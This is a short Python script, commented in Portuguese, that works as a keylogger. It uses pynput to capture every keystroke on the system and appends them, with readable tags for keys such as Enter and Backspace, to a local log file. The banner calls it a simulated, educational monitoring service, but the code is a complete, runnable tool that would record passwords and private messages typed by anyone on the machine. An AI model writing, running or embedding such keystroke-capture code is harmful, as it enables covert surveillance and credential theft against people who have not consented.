import os
from pynput.keyboard import Listener

# Configurações de caminho baseadas na sua estrutura
PASTA_LOGS = "logs"
ARQUIVO_LOG = os.path.join(PASTA_LOGS, "log_sistema.txt")

# Garante que a pasta logs existe (Cria se necessário)
if not os.path.exists(PASTA_LOGS):
    os.makedirs(PASTA_LOGS)
    print(f"[*] Pasta '{PASTA_LOGS}' criada com sucesso.")

def log_tecla(tecla):
    """Função que processa e salva cada tecla pressionada."""
    # Limpa a formatação da tecla (remove as aspas simples)
    t = str(tecla).replace("'", "")
    
    # Mapeamento de teclas especiais para ficar legível no log
    if t == "Key.space":
        t = " "
    elif t == "Key.enter":
        t = "\n[ENTER]\n"
    elif t == "Key.backspace":
        t = " [BACKSPACE] "
    elif t == "Key.caps_lock":
        t = " [CAPS] "
    elif "Key" in t:
        # Outras teclas como Shift, Ctrl, etc.
        t = f" [{t.replace('Key.', '')}] "

    # Escrita no arquivo de log (Modo 'a' de Append - adiciona ao final)
    try:
        with open(ARQUIVO_LOG, "a", encoding="utf-8") as f:
            f.write(t)
    except Exception as e:
        print(f"[-] Erro ao gravar log: {e}")

if __name__ == "__main__":
    print("="*50)
    print("SERVIÇO DE MONITORAMENTO DE ENTRADA (SIMULADO)")
    print("="*50)
    print(f"[*] Gravando dados em: {ARQUIVO_LOG}")
    print("[!] ATENÇÃO: Esta é uma atividade educacional.")
    print("[*] Pressione 'Ctrl + C' no terminal para encerrar.")
    print("="*50)

    # Inicia o 'ouvinte' do teclado
    try:
        with Listener(on_press=log_tecla) as listener:
            listener.join()
    except KeyboardInterrupt:
        print("\n\n[+] Serviço encerrado pelo usuário.")
        print("[+] Verifique o arquivo de log para ver as capturas.")